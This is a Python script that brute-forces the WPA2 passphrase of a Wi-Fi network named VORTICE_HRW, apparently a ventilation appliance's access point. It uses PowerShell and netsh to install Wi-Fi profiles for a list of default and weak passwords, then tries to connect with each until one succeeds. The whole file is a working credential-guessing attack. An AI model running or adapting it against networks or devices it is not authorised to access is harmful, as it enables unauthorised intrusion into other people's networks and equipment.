#!/usr/bin/env python3
"""Try a list of PSKs against VORTICE_HRW."""
import subprocess
import time
import os
import tempfile

def run_ps(snippet, capture=True):
    return subprocess.run(["powershell", "-NoProfile", "-Command", snippet],
                          capture_output=capture, text=True, timeout=30).stdout

def scan_for_vortice():
    out = run_ps("(netsh wlan show networks mode=bssid) | Select-String 'VORTICE'")
    return "VORTICE_HRW" in out

def install_profile(ssid, psk, name, iface="WiFi"):
    hex_ssid = ''.join(f'{ord(c):02X}' for c in ssid)
    xml = f"""<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
\t<name>{name}</name>
\t<SSIDConfig>
\t\t<SSID>
\t\t\t<hex>{hex_ssid}</hex>
\t\t\t<name>{ssid}</name>
\t\t</SSID>
\t</SSIDConfig>
\t<connectionType>ESS</connectionType>
\t<connectionMode>manual</connectionMode>
\t<MSM>
\t\t<security>
\t\t\t<authEncryption>
\t\t\t\t<authentication>WPA2PSK</authentication>
\t\t\t\t<encryption>AES</encryption>
\t\t\t\t<useOneX>false</useOneX>
\t\t\t</authEncryption>
\t\t\t<sharedKey>
\t\t\t\t<keyType>passPhrase</keyType>
\t\t\t\t<protected>false</protected>
\t\t\t\t<keyValue>{psk}</keyValue>
\t\t\t</sharedKey>
\t\t</security>
\t</MSM>
\t<MacRandomization xmlns="http://www.microsoft.com/networking/WLAN/profile/v3">
\t\t<enableRandomization>false</enableRandomization>
\t\t<randomizationSeed>1303283007</randomizationSeed>
\t</MacRandomization>
</WLANProfile>"""
    with tempfile.NamedTemporaryFile("w", delete=False, suffix=".xml", encoding="ascii") as f:
        f.write(xml); path = f.name
    res = run_ps(f"netsh wlan add profile filename='{path}' interface={iface} user=all 2>&1")
    try: os.unlink(path)
    except: pass
    return "added on" in res or "added" in res

def try_connect(name, iface="WiFi"):
    run_ps(f"netsh wlan connect name='{name}' interface={iface} 2>$null | Out-Null")
    time.sleep(2.0)
    state = run_ps(f"(netsh wlan show interfaces) | Select-String 'State\\s+:\\s+(\\w+)' -AllMatches | ForEach-Object {{ $_.Matches[0].Groups[1].Value }}")
    states = [s.strip() for s in state.strip().splitlines() if s.strip()]
    return states

PSKS = [
    "12345678",
    "123456789",
    "1234567890",
    "123456789a",
    "password",
    "vortice",
    "Vortice",
    "airguard",
    "AirGuard",
    "helty",
    "Helty",
    "VMC",
    "HRW",
    "HRW12345",
    "Helty123",
    "admin",
    "00000000",
    "87654321",
    "123123",
    "1234",
    "12345",
    "0000",
    "1111",
    "11223344",
    "VorticeHRW",
    "vorticehrw",
    "VorticeHRW123",
]

# Wait for Vortice visible
print("Waiting for VORTICE_HRW visible...")
for _ in range(60):
    if scan_for_vortice():
        print("  visible")
        break
    time.sleep(2)
else:
    print("  not visible after 120s")
    raise SystemExit(1)

# Install all profiles
for i, psk in enumerate(PSKS):
    name = f"V_P_{i:02d}"
    if install_profile("VORTICE_HRW", psk, name):
        pass  # ok
    else:
        print(f"  Failed to install profile for '{psk}'")

# Try each in a tight loop while Vortice is visible
attempts = 0
for iteration in range(40):
    if not scan_for_vortice():
        print(f"[t={iteration*3}s] Vortice not visible - waiting")
        time.sleep(3)
        continue
    for i, psk in enumerate(PSKS):
        name = f"V_P_{i:02d}"
        states = try_connect(name)
        attempts += 1
        if any("connected" in s.lower() for s in states):
            print(f"!!! CONNECTED with PSK='{psk}' states={states}")
            time.sleep(5)
            # Don't break, continue trying others but record
    state = run_ps(f"(netsh wlan show interfaces) | Select-String 'SSID|State|Profile|BSSID'")
    print(f"[t={iteration*3}s] attempt={attempts}: {state.strip()[:300]}")
    if "VORTICE_HRW" in state and "connected" in state.lower():
        print("SUCCESS - leave connected")
        break
    time.sleep(1)

print("Done")